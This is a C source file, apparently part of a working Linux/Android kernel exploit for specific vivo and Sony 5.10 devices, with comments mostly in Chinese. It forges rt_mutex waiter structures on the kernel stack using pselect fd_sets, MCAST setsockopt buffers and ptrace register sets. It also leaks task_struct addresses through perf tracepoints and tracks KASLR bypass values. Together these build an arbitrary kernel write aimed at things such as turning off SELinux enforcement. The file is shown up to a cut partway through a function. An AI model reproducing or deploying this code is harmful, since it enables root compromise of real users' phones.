#include "common.h"
#include "runtime_struct_offsets.h"
#include <arpa/inet.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <time.h>
static double fops_elapsed_ms(struct timespec *ref) {
  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  return (now.tv_sec - ref->tv_sec) * 1000.0 + (now.tv_nsec - ref->tv_nsec) / 1e6;
}
extern int pselect_custom_write;
extern uintptr_t pselect_custom_target;
extern uintptr_t fake_right;

#define PSELECT_CFI_ROUTE_ATTEMPTS 8
#define PSELECT_EXPECTED_READY 9

atomic_int cfi_stage_done;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
int kaslr_step;
uint64_t kaslr_fops_alias;
uint64_t kaslr_open_ptr;
uint64_t kaslr_ioctl_ptr;
uint64_t kaslr_mmap_ptr;
uint64_t kaslr_release_ptr;
uint64_t kaslr_show_fdinfo_ptr;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t kaslr_expected_ioctl;
uint64_t kaslr_expected_mmap;
uint64_t kaslr_expected_release;
uint64_t kaslr_expected_show_fdinfo;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;

/* Per-attempt shift sweep: when GLK_SHIFT_SWEEP=1, each route attempt uses a
 * different waiter shift so one leaked page can probe several stack offsets. */
static int g_shift_sweep_index = -1;

static int route_delay_usec(int attempt) {
  /* custom_write 原来强制 delay=0，导致 consumer 在 select 进入内核前就开火，
   * PI 链读到尚未铺好的栈。改为走默认阶梯（首档 50ms）。 */
  int default_delay = -1;
  int override = env_int_range("PSELECT_ROUTE_DELAY_USEC",
                               default_delay, -1, 1000000);
  if (override >= 0) {
    return override;
  }

  static const int delays[] = {
    50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
  };

  int count = (int)(sizeof(delays) / sizeof(delays[0]));
  return delays[(attempt - 1) % count];
}

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

uint64_t fdset_get_word(const fd_set *set, int word) {
  const unsigned long *bits = (const unsigned long *)set;
  return bits[word];
}

static int pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
}

static int pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

static void pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int shift = env_int_range("PSELECT_SHIFT", PSELECT_WAITER_WORD_SHIFT, -14, 14);
  if (g_shift_sweep_index >= 0) shift = g_shift_sweep_index;
  int global_word = shift + waiter_word;
  int placed = pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    pr_warning("pselect cannot place %s waiter_word=%d global_word=%d "
               "words_per_set=%d nfds=%d\n",
               name, waiter_word, global_word, words_per_set,
               PSELECT_ROUTE_NFDS);
  }
}

void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  (void)write_fd;

  int high_read = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_read < 0) {
    pr_warning("pselect F_DUPFD read errno=%d\n", errno);
    return;
  }
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(high_read, fd);
    }
  }
  close(high_read);
  dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  if (env_flag("PSELECT_SIMPLE_LAYOUT", 0)) {
    fdset_put_word(in, 0, fake_w0);
    fdset_put_word(in, 3, 0);
    fdset_put_word(ex, 0,
                   pselect_custom_write_enabled() ? fake_task :
                   text_addr(INIT_TASK));
    fdset_put_word(ex, 1, fake_lock);
    fdset_put_word(ex, 2, 3);
    fdset_put_word(ex, 3, 0);
    return;
  }

  int compact = active_offsets && active_offsets->waiter_compact;

  int words_per_set = pselect_words_per_set();

  if (compact && getenv("GLK_PROBE") && getenv("GLK_PROBE")[0] == '4') {
    /* 判定幽灵+重叠：整个 fd_set 位图填非法锁指针。只要 pi_blocked_on 落在
     * 位图覆盖范围内，rt_mutex_adjust_prio_chain 的 [4] 会读到 0xdead...
     * 并在 trylock 处缺页 panic —— 证明「幽灵存在且栈帧重叠」。
     * 配合 GLK_OWNER0 使用：即使错位读到合法指针，链也会在 [9] 干净返回。 */
    for (int g = 0; g < words_per_set * 3; g++) {
      pselect_put_global_word(in, out, ex, words_per_set, g,
                              0xdead000000003000ULL);
    }
    pr_warning("GLK_PROBE4: all fd_set words -> 0xdead000000003000\n");
    return;
  }

  if (compact && env_flag("GLK_SCAN", 0)) {
    /* 官方 5.10 写法（Sony 5.10.236 profile 同款）：栈上 waiter 的
     * tree_entry 直接携带写入原语 —— pc=写入值、rb_left=目标、rb_right=0。
     * PI 链在 rt_mutex_dequeue 的 rb_erase case 2 里执行
     *   *(target) = pc
     * 早于 fake_task，不需要走到 [11] 的 pi_tree 擦除。
     *
     * 先用 fake_lock 填满整个位图，让任意错位下 waiter->lock 都读到合法
     * 指针（否则错位读到 0 会在 trylock 处空指针 panic）；再按当前
     * PSELECT_SHIFT 放置官方字段。tree_right 必须为 0（case 2 的前置条件），
     * 其余字段填 fake_lock 以避免错位时出现小数值指针。
     * prio 不填 140 而填 fake_lock：错位时 140 会被当成 parent 指针解引用。 */
    for (int g = 0; g < words_per_set * 3; g++) {
      pselect_put_global_word(in, out, ex, words_per_set, g, fake_lock);
    }
    struct scan_word {
      int word;
      uint64_t value;
      const char *name;
    };
    struct scan_word scan_words[] = {
      {0, fake_right, "tree_pc"},
      {1, 0, "tree_right"},
      {2, pselect_custom_target, "tree_left"},
      {3, fake_right, "pi_pc"},
      {4, fake_lock, "pi_right"},
      {5, pselect_custom_target, "pi_left"},
      {6, fake_task, "task"},
      {7, fake_lock, "lock"},
      {8, fake_lock, "prio"},
      {9, fake_lock, "deadline"},
      {10, fake_lock, "ww_ctx"},
    };
    for (size_t i = 0; i < sizeof(scan_words) / sizeof(scan_words[0]); i++) {
      pselect_put_waiter_word(in, out, ex, words_per_set,
                              scan_words[i].word, scan_words[i].value,
                              scan_words[i].name);
    }
    return;
  }
  struct pselect_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  };

  struct pselect_waiter_word words_compact[] = {
    {2, 0, "tree_left"},
    {3, 0, "pi_parent"},
    {4, 0, "pi_right"},
    {5, 0, "pi_left"},
    {6, pselect_custom_write_enabled() ? fake_task : text_addr(INIT_TASK), "task"},
    {7, fake_lock, "lock"},
    {8, 0, "prio"},
    {9, 0, "deadline"},
  };

  struct pselect_waiter_word words[] = {
    {2, 0, "tree_pc"},
    {3, 0, "tree_right"},
    {4, 0, "tree_left"},
    {5, 1, "tree_prio"},
    {6, 0, "tree_deadline"},
    {7, 0, "pi_parent"},
    {8, 0, "pi_right"},
    {9, 0, "pi_left"},
    {10, 1, "pi_prio"},
    {11, 0, "pi_deadline"},
    {12, pselect_custom_write_enabled() ? fake_task : text_addr(INIT_TASK),
     "task"},
    {13, fake_lock, "lock"},
    {14, 3, "wake_state"},
  };

  struct pselect_waiter_word *active_words = compact ? words_compact : words;
  size_t active_count = compact
      ? sizeof(words_compact) / sizeof(words_compact[0])
      : sizeof(words) / sizeof(words[0]);

  for (size_t i = 0; i < active_count; i++) {
    struct pselect_waiter_word *w = &active_words[i];
    pselect_put_waiter_word(
        in, out, ex, words_per_set, w->word, w->value, w->name);
  }
}

/* ===== native MCAST 载体 =====
 *
 * vivo 5.10.246 (PD2353) 栈几何（PD2353 14.0.14.21 OTA boot.img 反汇编；
 * rt_mutex 函数尺寸与设备 panic 日志、全局符号偏移均一致）：
 *   futex 链: __arm64_sys_futex 0xe0 + do_futex 0xc0 + futex_wait_requeue_pi 0x1b0，
 *             rt_waiter 在 fwrp sp+0x20              => A = S - 0x330
 *   MCAST 链: __arm64_sys_setsockopt 0x10 + __sys_setsockopt 0x80 +
 *             sock_common_setsockopt 0x40 + tcp_setsockopt 0x40 +
 *             ip_setsockopt 0x2a0，
 *             native group_source_req(0x108) 在 ip sp+0x20 => B = S - 0x390
 *   => A = B + 0x60；A.task(B+0x90)、A.lock(B+0x98) 等全部落在 0x108 内。
 *
 * 对照：native select 的 B = S - 0x240（在 A 上方 0xF0，够不到）；
 * compat MCAST 的 B = S - 0x288（也在 A 上方 0xA8，够不到）。所以 vivo 上
 * 唯一可用载体是 64 位 native MCAST。
 */
#define MCAST_BUF_LEN 0x108
#define MCAST_DEFAULT_WAITER_OFF 0x60
#define MCAST_JOIN_SOURCE_GROUP_OPT 46

static int mcast_waiter_offset(void) {
  int off = (active_offsets && active_offsets->mcast_waiter_off)
                ? (int)active_offsets->mcast_waiter_off
                : MCAST_DEFAULT_WAITER_OFF;
  return env_int_range("MCAST_WAITER_OFF", off, 0, MCAST_BUF_LEN - 8);
}

static void mcast_put_word_at(unsigned char *buf, int off, uint64_t value) {
  if (off < 0 || off + 8 > MCAST_BUF_LEN) return;
  memcpy(buf + off, &value, sizeof(value));
}

static void mcast_fill_words(unsigned char *buf, uint64_t value) {
  for (int off = 0; off + 8 <= MCAST_BUF_LEN; off += 8) {
    mcast_put_word_at(buf, off, value);
  }
}

static void mcast_put_waiter_word(
    unsigned char *buf, int waiter_word, uint64_t value, const char *name) {
  int off = mcast_waiter_offset() + waiter_word * 8;
  if (off < 0 || off + 8 > MCAST_BUF_LEN) {
    pr_warning("mcast cannot place %s waiter_word=%d off=%d\n",
               name, waiter_word, off);
    return;
  }
  mcast_put_word_at(buf, off, value);
}

/* ===== ptrace 载体（最深的一层栈缓冲区） =====
 *
 * PTRACE_SETREGSET(NT_PRFPREG) 在 fpr_set 的栈帧里 memset 出
 * struct user_fpsimd_state（0x210 字节，位于 sp+0x20），随后把用户数据整块
 * 拷进去；拷贝发生在内容校验之前，实测 len=0x210 返回 0。
 *
 * OTA 几何：el0_svc_common → __arm64_sys_ptrace(0x10) → sys_ptrace(0x40) →
 * arch_ptrace(0x10) → ptrace_request(0x170) → ptrace_regset(0x40) →
 * fpr_set(0x280) ⇒ B = S - 0x470，窗口 [S-0x470, S-0x260)。
 * 设备 perf 实测 ptrace_regset 帧底在 S-0x290（比 OTA 深 0x80），真实窗口
 * 可能整体再深 0x80；扫描范围同时覆盖两种可能。
 */
#define PTRACE_CARRIER_LEN 0x210
#define PTRACE_SETREGSET_OP 0x4205
#define NT_PRFPREG_OP 2

static int g_ptrace_child = -1;

/* 由 waiter 线程自己 fork 一个被 TRACEME + SIGSTOP 停住的子进程；之后每次
 * SETREGSET 都会把用户缓冲区拷到当前线程（waiter）的内核栈上。 */
static int ptrace_carrier_setup(void) {
  pid_t pid = fork();
  if (pid == 0) {
    syscall(SYS_ptrace, 0 /*PTRACE_TRACEME*/, 0, 0, 0);
    raise(SIGSTOP);
    for (;;) pause();
    _exit(0);
  }
  if (pid < 0) return -1;
  int st = 0;
  while (waitpid(pid, &st, 0) < 0) {
    if (errno != EINTR) return -1;
  }
  if (!WIFSTOPPED(st)) return -1;
  g_ptrace_child = (int)pid;
  return 0;
}

static int ptrace_carrier_call(unsigned char *buf, int len) {
  struct iovec iov;
  iov.iov_base = buf;
  iov.iov_len = (size_t)len;
  errno = 0;
  return (int)syscall(SYS_ptrace, PTRACE_SETREGSET_OP, g_ptrace_child,
                      NT_PRFPREG_OP, &iov);
}

/* 零区 slot 分配（每 0x100 一个）：
 *   0      = 伪 task（empty_zero_page 基址；task+0x86C 的 pi_lock 仍在页内，
 *            这样 try_to_wake_up 才能安全地提前返回）
 *   1..15  = empty_zero_page 其余 slot
 *   16..45 = __hyp_bss 的 slot（上界 45：46 的 parent 写会越过 __hyp_bss_end）
 * empty_zero_page 偏移 0 会被 mode3 的写原语改成非零，所以 slot 0 只当伪 task，
 * 不当 fake lock。 */
static uintptr_t zero_slot_addr(int idx, uintptr_t zpage, uintptr_t hyp) {
  if (idx <= 0) return zpage;
  if (idx <= 15) return zpage + (uintptr_t)idx * 0x100;
  if (!hyp) return zpage + (uintptr_t)idx * 0x100;
  return hyp + (uintptr_t)(idx - 15) * 0x100;
}

/* 缓冲区长度可变的版本（ptrace 的 0x210 超过 MCAST_BUF_LEN）。 */
static void buf_put_word_at(unsigned char *buf, int buf_len, int off,
                            uint64_t value) {
  if (off < 0 || off + 8 > buf_len) return;
  memcpy(buf + off, &value, sizeof(value));
}

static void buf_fill_words(unsigned char *buf, int buf_len, uint64_t value) {
  for (int off = 0; off + 8 <= buf_len; off += 8)
    buf_put_word_at(buf, buf_len, off, value);
}

/* ===== perf tracepoint 堆地址泄漏（W2 用） =====
 *
 * kmem_cache_alloc / kmem_cache_alloc_node 的 tracepoint 记录里带 ptr 和
 * bytes_req；PERF_SAMPLE_RAW 拷的是原始二进制结构，不经过 kptr_restrict 的
 * %p 过滤。fork() 的 task_struct 分配发生在父任务上下文里，且 bytes_req 恰好
 * 等于 slabinfo 里的 task_struct 对象大小（本机 0x13c0），所以对 pid=0 挂
 * 这两个 tracepoint 就能直接拿到子进程 task_struct 的地址。 */
struct trace_leak_ev {
  int fd;
  struct perf_event_mmap_page *meta;
  char *data;
  size_t data_size;
};

static uint64_t trace_point_id(const char *path) {
  char buf[32] = {0};
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) return 0;
  return strtoull(buf, NULL, 10);
}

static int trace_leak_open(struct trace_leak_ev *e, uint64_t id) {
  struct perf_event_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.type = PERF_TYPE_TRACEPOINT;
  attr.config = id;
  attr.sample_period = 1;
  attr.sample_type = PERF_SAMPLE_TID | PERF_SAMPLE_TIME | PERF_SAMPLE_RAW;
  attr.wakeup_events = 1;
  errno = 0;
  e->fd = (int)syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
  if (e->fd < 0) return -1;
  long page = sysconf(_SC_PAGESIZE);
  size_t len = (size_t)(1 + 8) * (size_t)page;
  void *base = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, e->fd, 0);
  if (base == MAP_FAILED) {
    close(e->fd);
    e->fd = -1;
    return -1;
  }
  e->meta = (struct perf_event_mmap_page *)base;
  e->data = (char *)base + page;
  e->data_size = len - (size_t)page;
  ioctl(e->fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(e->fd, PERF_EVENT_IOC_ENABLE, 0);
  return 0;
}

/* 扫一遍 ring，返回第一个 bytes_req == want 的分配地址（0 = 没找到）。 */
static uint64_t trace_leak_scan(struct trace_leak_ev *e, uint64_t want) {
  if (e->fd < 0) return 0;
  __sync_synchronize();
  uint64_t head = e->meta->data_head;
  uint64_t tail = e->meta->data_tail;
  size_t used = (size_t)(head - tail);
  if (used > e->data_size) used = e->data_size;
  size_t off = 0;
  uint64_t found = 0;
  while (off + sizeof(struct perf_event_header) <= used) {
    struct perf_event_header *h =
        (struct perf_event_header *)(e->data + ((tail + off) % e->data_size));
    if (h->size < sizeof(*h) || off + h->size > used) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      char *p = (char *)h + sizeof(*h);
      char *hend = (char *)h + h->size;
      uint32_t sz = 0;
      if (p + 8 <= hend) p += 8;              /* pid,tid */
      if (p + 8 <= hend) p += 8;              /* time */
      if (p + 4 <= hend) { memcpy(&sz, p, 4); p += 4; }
      if (p + sz <= hend && sz >= 48) {
        uint64_t ptr, req;
        memcpy(&ptr, p + 16, 8);
        memcpy(&req, p + 24, 8);
        if (req == want) {
          found = ptr;
          break;
        }
      }
    }
    off += h->size;
  }
  e->meta->data_tail = tail + off;
  return found;
}

/* ===== GLK_ZEROLOCK：不依赖 skb 喷页的 W1 路径 =====
 *
 * 官方 5.10 写法在 PI 链 [7] 的 rb_erase 里执行 *(tree_left) = tree_pc。
 * 只要 fake lock 指向一个「运行期全零」的内核地址，[5] trylock、[9] owner=0
 * 都能干净通过，不需要 fake_task/fake_w0/喷页。
 *
 * vivo PD2353 的 __hyp_bss_start..__hyp_bss_end（0x2d3a000..0x2d3c000）是
 * KVM nVHE 的 .bss 源副本：普通手机不跑 VM，运行期保持全零。用它当 lock：
 *   lock+0x00 wait_lock=0, +0x08 waiters.rb_node=0, +0x10 leftmost=0, +0x18 owner=0
 * 写入值取 lock+0x100（同为全零区，byte0=0x00 清 enforcing，byte2!=0 保 initialized），
 * 这样 [7] 的 parent 写落在 lock+0x108，不会污染 lock 的 waiters 根，
 * 后续 rt_mutex_enqueue 仍以 NULL 为根安全插入。
 * [9] 发现 top waiter 从 NULL 变成 A，会 wake_up_process(A->task)。
 * 这里不能让 A->task 指向 init_task：waiter 与 init_task 都在 CPU0，
 * 而 sched_setattr 路径此时正持有 CPU0 的 rq lock，wake 同一 rq 会自死锁。
 * 把 A->task 指向零区本身当伪 task：state=0(TASK_RUNNING)，
 * try_to_wake_up 取完 pi_lock 后看到 state 不匹配就提前返回，不碰 rq lock。
 */
static uintptr_t zerolock_base(void) {
  const char *ov = getenv("GLK_ZL_OFF");
  uint64_t off = 0;
  if (ov && ov[0]) {
    off = strtoull(ov, NULL, 0);
  } else if (active_offsets && active_offsets->off_hyp_bss) {
    off = active_offsets->off_hyp_bss;
  }
  if (!off) return 0;
  return kaddr(KIMAGE_TEXT_BASE + off);
}

static void prepare_zerolock_buffer(unsigned char *buf, uintptr_t target) {
  memset(buf, 0, MCAST_BUF_LEN);
  if (getenv("GLK_PROBE") && getenv("GLK_PROBE")[0] == '4') {
    /* 覆盖测试：整个缓冲填非法指针。若 A 真在 waiter_off，链 [5]
     * 读 0xdead... 会缺页 panic（PC 不同于 +0x188）。 */
    mcast_fill_words(buf, 0xdead000000003000ULL);
    pr_warning("GLK_PROBE4: zerolock buffer all 0xdead\n");
    return;
  }
  uintptr_t z = zerolock_base();
  int off = mcast_waiter_offset();
  uintptr_t value = z + 0x100;
  uint64_t task = z;  /* 伪 task：state=0、pi_lock=0，wake 时提前返回 */
  mcast_put_word_at(buf, off + 0x00, value);   /* tree_entry.rb_parent_color */
  mcast_put_word_at(buf, off + 0x08, 0);       /* tree_entry.rb_right */
  mcast_put_word_at(buf, off + 0x10, target);  /* tree_entry.rb_left */
  mcast_put_word_at(buf, off + 0x18, 0);       /* pi_tree 不用 */
  mcast_put_word_at(buf, off + 0x20, 0);
  mcast_put_word_at(buf, off + 0x28, 0);
  mcast_put_word_at(buf, off + 0x30, task);    /* A->task（[9] 唤醒用） */
  mcast_put_word_at(buf, off + 0x38, z);       /* A->lock = 零区 */
  mcast_put_word_at(buf, off + 0x40, 0);       /* prio */
  mcast_put_word_at(buf, off + 0x48, 0);       /* deadline */
  pr_info("zerolock: z=%016zx value=%016zx target=%016zx task=%016llx\n",
          z, value, target, (unsigned long long)task);
}

/* 与 prepare_pselect_fdsets 使用同一套 waiter 字段布局，只把落点换成
 * ip_setsockopt 的 0x108 缓冲区。 */
static void prepare_mcast_waiter_buffer(unsigned char *buf) {
  memset(buf, 0, MCAST_BUF_LEN);
  int compact = active_offsets && active_offsets->waiter_compact;

  if (compact && getenv("GLK_PROBE") && getenv("GLK_PROBE")[0] == '4') {
    /* 判定幽灵+重叠：整个缓冲区填非法锁指针。只要 A 落在缓冲区内，
     * PI 链 [4]/[5] 读 0xdead... 会缺页，panic PC 不同于 +0x188。 */
    mcast_fill_words(buf, 0xdead000000003000ULL);
    pr_warning("GLK_PROBE4: all mcast words -> 0xdead000000003000\n");
    return;
  }

  if (compact && env_flag("GLK_SCAN", 0)) {
    /* 官方 5.10 写法：栈 waiter 的 tree_entry 直接携带写入原语。
     * 先用 fake_lock 填满，错位时 lock 字段仍读到合法指针。 */
    mcast_fill_words(buf, fake_lock);
    struct mcast_scan_word {
      int word;
      uint64_t value;
      const char *name;
    };
    struct mcast_scan_word scan_words[] = {
      {0, fake_right, "tree_pc"},
      {1, 0, "tree_right"},
      {2, pselect_custom_target, "tree_left"},
      {3, fake_right, "pi_pc"},
      {4, fake_lock, "pi_right"},
      {5, pselect_custom_target, "pi_left"},
      {6, fake_task, "task"},
      {7, fake_lock, "lock"},
      {8, fake_lock, "prio"},
      {9, fake_lock, "deadline"},
      {10, fake_lock, "ww_ctx"},
    };
    for (size_t i = 0; i < sizeof(scan_words) / sizeof(scan_words[0]); i++) {
      mcast_put_waiter_word(buf, scan_words[i].word, scan_words[i].value,
                            scan_words[i].name);
    }
    return;
  }

  struct mcast_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  };

  struct mcast_waiter_word words_compact[] = {
    {2, 0, "tree_left"},
    {3, 0, "pi_parent"},
    {4, 0, "pi_right"},
    {5, 0, "pi_left"},
    {6, pselect_custom_write_enabled() ? fake_task : text_addr(INIT_TASK),
     "task"},
    {7, fake_lock, "lock"},
    {8, 0, "prio"},
    {9, 0, "deadline"},
  };

  struct mcast_waiter_word words[] = {
    {2, 0, "tree_pc"},
    {3, 0, "tree_right"},
    {4, 0, "tree_left"},
    {5, 1, "tree_prio"},
    {6, 0, "tree_deadline"},
    {7, 0, "pi_parent"},
    {8, 0, "pi_right"},
    {9, 0, "pi_left"},
    {10, 1, "pi_prio"},
    {11, 0, "pi_deadline"},
    {12, pselect_custom_write_enabled() ? fake_task : text_addr(INIT_TASK),
     "task"},
    {13, fake_lock, "lock"},
    {14, 3, "wake_state"},
  };

  struct mcast_waiter_word *active_words = compact ? words_compact : words;
  size_t active_count = compact
      ? sizeof(words_compact) / sizeof(words_compact[0])
      : sizeof(words) / sizeof(words[0]);
  for (size_t i = 0; i < active_count; i++) {
    mcast_put_waiter_word(buf, active_words[i].word, active_words[i].value,
                          active_words[i].name);
  }
}

void do_mcast_fake_lock_route(void) {
  int zerolock = env_flag("GLK_ZEROLOCK", 0);
  if (zerolock && !zerolock_base()) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("zerolock route: no off_hyp_bss for this device\n");
    return;
  }
  if (!zerolock && (!page_base || !fake_lock || !fake_fops)) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("mcast route missing kernel page base=%016zx lock=%016zx "
             "fops=%016zx\n", page_base, fake_lock, fake_fops);
    return;
  }

  struct timespec route_t0;
  clock_gettime(CLOCK_MONOTONIC, &route_t0);

  int fd = socket(AF_INET, SOCK_STREAM, 0);
  if (fd < 0) {
    cfi_last_step = 31;
    cfi_last_errno = errno;
    pr_error("mcast socket errno=%d\n", errno);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  int max_attempts = env_int_range("MCAST_ROUTE_ATTEMPTS", 1, 1, 16);
  for (int route_attempt = 1; route_attempt <= max_attempts; route_attempt++) {
    if (route_attempt != 1 && !zerolock) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
        pr_error("mcast retry page prepare failed attempt=%d\n", route_attempt);
        break;
      }
    }

    unsigned char buf[MCAST_BUF_LEN];
    if (zerolock) {
      prepare_zerolock_buffer(buf, pselect_custom_target);
    } else {
      prepare_mcast_waiter_buffer(buf);
    }
    int waiter_off = mcast_waiter_offset();
    uint64_t lock_word = 0;
    memcpy(&lock_word, buf + waiter_off + 0x38, sizeof(lock_word));
    pr_info("mcast route setup attempt=%d zerolock=%d page=%016zx "
            "fake_lock=%016zx fake_w0=%016zx fake_task=%016zx waiter_off=%d "
            "lock_word=%016llx\n",
            route_attempt, zerolock, page_base, fake_lock, fake_w0, fake_task,
            waiter_off, (unsigned long long)lock_word);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&consumer_done, 0);
    atomic_store(&punch_consume_stop, 0);
    atomic_store(&main_route_delay_usec, 0);

    /* 先在 syscall 内完成 0x108 拷贝，返回后再让 consumer 触发 PI 链：
     * 避免「链先走、栈还没铺好」的竞态。
     * 注意：setsockopt 返回后到 consumer 开火之间不能有任何 syscall——
     * pr_info 的 write() 会把同一段内核栈重新覆盖掉。日志留到链跑完再打。 */
    errno = 0;
    int ret = setsockopt(fd, SOL_IP, MCAST_JOIN_SOURCE_GROUP_OPT,
                         buf, sizeof(buf));
    int saved_errno = errno;

    atomic_store(&punch_consume_go, route_attempt);
    /* 纯用户态自旋：这期间不能有任何 syscall，否则会覆盖刚铺好的栈帧。
     * 必须等 consumer_done（sched_setattr 完整返回）而不是 calls
     * （刚发起），否则会在链还没走完时误判失败并重喷页。 */
    for (volatile unsigned long spin = 0; spin < 400000000UL; spin++) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&consumer_done) > 0) break;
    }
    atomic_store(&punch_consume_go, 0);
    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("mcast route attempt=%d calls=%d success=%d setopt=%d/%d +%.0fms\n",
            route_attempt, calls, success, ret, saved_errno,
            fops_elapsed_ms(&route_t0));

    int route_signal = calls > 0 && success > 0;
    if (route_signal) {
      if (pselect_custom_write_enabled()) {
        cfi_last_step = 0;
        cfi_last_errno = 0;
        route_verified = 1;
        if (active_offsets && active_offsets->off_system_unbound_wq &&
            !root_child_done) {
          try_cfi_stage();
        }
      } else if (try_cfi_stage()) {
        cfi_last_step = 0;
        cfi_last_errno = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else {
      cfi_last_step = 33;
      cfi_last_errno = saved_errno;
    }
    if (route_verified) break;
  }
  close(fd);
  pr_info("mcast route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

/* ===== MCAST 几何扫描 =====
 *
 * 目的：设备内核构建（14.0.14.16 / gf078fbf46bfa）与手上 OTA 镜像
 * （14.0.14.21 / g13957c4256ba）不是同一份，futex_wait_requeue_pi /
 * ip_setsockopt 的栈帧可能差 0x10~0x20，导致 rt_waiter(A) 落不到固定的
 * 0x60。这里实测 A 在 0x108 MCAST 缓冲区内的真实字节偏移。
 *
 * 两种模式（GLK_MCAST_SCAN=1/2）：
 *
 *  1) 挂起探针（默认，最安全）：整块缓冲区填成同一个零区地址 Z，只在候选
 *     偏移 k 的 lock 字段放一个「首字非零」的内核地址（sysctl_bootid）。
 *     - 命中（A 就在 k）：链 [4] lock=bootid，[5] trylock 因首字非零失败，
 *       在 retry 里无限重试 → consumer_done 不增长，可判为命中。
 *     - 未命中：A 的所有字段都读到 Z（零区），[5] trylock 成功、[9]
 *       owner=0、wake_up_process(Z) 因 state=0 提前返回，链干净走完。
 *     因此错位永远不 panic、不 hang，一轮就能扫完所有候选。代价是命中那次
 *     会卡死 consumer 线程，需要重启后再用找到的偏移跑 W1。
 *
 *  2) 回读探针（GLK_MCAST_SCAN=2）：在候选 k 铺完整写原语
 *     （tree.pc=Z+0x100 / tree.right=0 / tree.left=bootid），链 [7] 执行
 *     *(bootid)=Z+0x100，再从 /proc/sys/kernel/random/boot_id 读回比对。
 *     命中无副作用，但错位若让 A->lock 落到 right(0)/left(bootid) 上会
 *     panic 或 hang，因此有风险，只在模式 1 不可用时用。
 *
 * 每个候选使用独立的 Z（零区内按 0x100 步进），避免上一轮 PI 链把 A 挂进
 * 同一棵 rb 树后影响下一轮。
 */
#define MCAST_SCAN_MAX_CANDIDATES 48
#define MCAST_SCAN_PREFLIGHT_SLOT 22
#define MCAST_SCAN_W1_SLOT 23
#define MCAST_SCAN_WAIT_SPINS 400000000UL

static int scan_hex_value(char c) {
  if (c >= '0' && c <= '9') return c - '0';
  if (c >= 'a' && c <= 'f') return c - 'a' + 10;
  if (c >= 'A' && c <= 'F') return c - 'A' + 10;
  return -1;
}

/* 读一个新 mmap 的匿名页头 8 字节。未写过的匿名页由 empty_zero_page
 * 承载读故障，所以内核里零页被改过就能在这里读回来（进程未开 MTE 时）。
 * 返回 0 成功，<0 失败。 */
static int zeropage_read64(uint64_t *out) {
  void *p = mmap(NULL, 4096, PROT_READ, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (p == MAP_FAILED) return -1;
  memcpy(out, p, sizeof(*out));
  munmap(p, 4096);
  return 0;
}

/* 读 /proc/sys/kernel/random/boot_id，按字节解析出前 16 字节。
 * 返回解析到的字节数，<0 表示失败。 */
static int read_boot_id_raw(unsigned char out[16]) {
  char buf[64];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) return -saved_errno;
  buf[n] = 0;
  int nibble = -1;
  int outn = 0;
  for (ssize_t i = 0; i < n && outn < 16; i++) {
